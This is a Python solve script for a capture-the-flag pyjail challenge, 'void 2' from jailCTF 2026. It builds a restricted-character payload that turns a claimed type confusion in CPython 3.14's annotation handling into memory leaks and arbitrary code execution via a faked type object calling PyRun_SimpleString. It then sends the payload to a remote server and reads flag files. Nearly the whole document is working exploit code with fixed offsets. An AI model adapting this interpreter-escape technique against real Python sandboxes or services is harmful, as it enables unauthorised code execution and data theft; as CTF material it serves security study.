#!/usr/bin/env python3
# void 2 (jailCTF 2026) pyjail solve.
#
# Harness (main.py):
#   {*"[](){}.@"} & set(x:=input(">>> ")) or min(x)>" ">exec(x)
# => exec(input) but input may contain NONE of  [ ] ( ) { } . @  and NO byte <= 0x20
#    (no whitespace). So: no call, no attribute, no subscript, no import, no decorator,
#    no and/or/not/ternary. Only names, literals, `= ; ,` and operators.
#
# Exploit outline (all charset-safe, verified on the pinned image
# python:3.14.6-slim-trixie@sha256:44dd04...):
#   1. Python 3.14 (PEP 649/749) compiles a module-level annotation `a:b` to bytecode that
#      stores a compiler-built empty set into the PLAIN, shadowable global
#      `__conditional_annotations__`, then runs `SET_ADD` on it. SET_ADD does NO PySet_Check,
#      so `__conditional_annotations__=<our bytes>;a:b` type-confuses our bytes as a PySetObject*.
#      Fake-set field offsets in a bytes' ob_sval: mask=data[0:8], table=data[8:16] (dereferenced).
#   2. ASLR defeat with operators only: `"%s"%__loader__` == '<...SourceFileLoader object at 0x..>'
#      (12 hex digits). Parse to int by end-anchored unpack + hexdigit = (c>"0")+(c>"1")+...+(c>"e").
#   3. Leak &int0 (libpython): make a leak buffer q, point the fake-set table at q's data
#      (qdata = L - DQ), SET_ADD writes &int0 into q[0:8]; unpack q -> int0.
#      PyRun_SimpleString = int0 - PYRUNOFF (offset fixed by the pinned libpython build).
#   4. RCE (execve is seccomp-blocked, so no system("cat")): build a fake PyTypeObject with
#      tp_richcompare (offset 0xC8) = PyRun_SimpleString, and a fake object whose ob_type points
#      at it and whose bytes are the command "exec(Q)". The 2nd annotation's SET_ADD (key int 1,
#      hash 1) hits a slot {key=&fake_object, hash=1} -> set_add_entry compares ->
#      Py_TYPE(fake_object)->tp_richcompare(fake_object, 1) == PyRun_SimpleString("exec(Q)").
#      (Py_INCREF bumps command byte0, so byte0 is pre-decremented.)  Q is a global holding a
#      pure-file-IO flag reader (open/read/os.write -> no fork/exec), so it works under seccomp.
#
# Deterministic constants (pinned image, main.py harness, this exact payload):
#   PYRUNOFF = 3881444     # PyRun_SimpleString = &int0 - PYRUNOFF
#   DQ = 1216              # qdata = L - DQ = id(q)+32
#   DZ = -912             # Zdata = L - DZ = id(Z)+32
import sys, socket, re

PYRUNOFF = 3881444
DQ, DZ = 1216, -912
FT, TPRC, ZLEN = 32, 200, 256
QCODE = b'import os,glob\nfor f in glob.glob("/flag*"):os.write(1,open(f,"rb").read())'


def ptr_build(dst, srcvar):
    s = ["_v0=%s&255" % srcvar]
    for i in range(1, 8):
        s.append("_v%d=%s>>%d&255" % (i, srcvar, 8 * i))
    s.append("%s=%s" % (dst, "+".join('b"%%c"%%_v%d' % i for i in range(8))))
    return ";".join(s)


def hexval(dst, c):
    s = ['_g%d=%s>"%s"' % (i, c, d) for i, d in enumerate("0123456789abcde")]
    s.append("%s=%s" % (dst, "+".join("_g%d" % i for i in range(15))))
    return ";".join(s)


def build_payload(dq=DQ, dz=DZ):
    qlit = 'b"' + "".join("\\x%02x" % c for c in QCODE) + '"'
    P = ['*_u,dB,dA,d9,d8,d7,d6,d5,d4,d3,d2,d1,d0,_g="%s"%__loader__']
    for name, c in [("_hB", "dB"), ("_hA", "dA"), ("_h9", "d9"), ("_h8", "d8"), ("_h7", "d7"),
                    ("_h6", "d6"), ("_h5", "d5"), ("_h4", "d4"), ("_h3", "d3"), ("_h2", "d2"),
                    ("_h1", "d1"), ("_h0", "d0")]:
        P.append(hexval(name, c))
    P.append("L=_hB*16**11+_hA*16**10+_h9*16**9+_h8*16**8+_h7*16**7+_h6*16**6+_h5*16**5"
             "+_h4*16**4+_h3*16**3+_h2*16**2+_h1*16+_h0")
    P.append('q=b"\\x00"*256')
    P.append("_qd=L-%d" % dq)
    P.append(ptr_build("_pl", "_qd"))
    P.append('fs_leak=b"\\xff\\xff\\xff\\xff\\x00\\x00\\x00\\x00"+_pl+b"\\x00"*80')
    P.append("__conditional_annotations__=fs_leak")
    P.append("a:b")
    P.append("_b0,_b1,_b2,_b3,_b4,_b5,_b6,_b7,*_rq=q")
    P.append("int0=_b0+_b1*256+_b2*65536+_b3*16777216+_b4*4294967296+_b5*1099511627776"
             "+_b6*281474976710656+_b7*72057594037927936")
    P.append("_pr=int0-%d" % PYRUNOFF)
    P.append("Q=" + qlit)
    P.append("Zdata=L-%d" % dz)
    P.append("_zt=Zdata+%d" % FT)
    P.append(ptr_build("_pt", "_zt"))
    P.append(ptr_build("_pz", "Zdata"))
    P.append(ptr_build("_ps", "_pr"))
    # command "exec(Q)" byte0 pre-decremented e->d ("dxec(Q)\x00"); ( and ) via \x28 \x29
    P.append('Z=b"dxec\\x28Q\\x29\\x00"+_pt+_pz+b"\\x01\\x00\\x00\\x00\\x00\\x00\\x00\\x00"'
             '+b"\\x00"*%d+_ps+b"\\x00"*%d' % (TPRC, ZLEN - 32 - TPRC - 8))
    P.append('fs_rce=b"\\xff\\x00\\x00\\x00\\x00\\x00\\x00\\x00"+_pz+b"\\x00"*80')
    P.append("__conditional_annotations__=fs_rce")
    P.append("c:d")
    return ";".join(P).encode()


def solve(host, port):
    pay = build_payload()
    assert not any(c in b"[](){}.@" or c <= 0x20 for c in pay), "charset violation!"
    s = socket.create_connection((host, port), timeout=15)
    s.settimeout(15)
    s.recv(64)                      # ">>> " prompt
    s.sendall(pay + b"\n")
    data = b""
    while True:
        try:
            d = s.recv(4096)
        except socket.timeout:
            break
        if not d:
            break
        data += d
        if b"jail{" in data:
            break
    s.close()
    m = re.search(rb"jail\{[^}]*\}", data)
    if m:
        print("[+] FLAG:", m.group().decode())
    else:
        print("[-] no flag. raw:", data[:200])
    return data


if __name__ == "__main__":
    host = sys.argv[1] if len(sys.argv) > 1 else "challs.pyjail.club"
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 19541
    print("[*] target %s:%d  (PYRUNOFF=%d DQ=%d DZ=%d)" % (host, port, PYRUNOFF, DQ, DZ))
    solve(host, port)
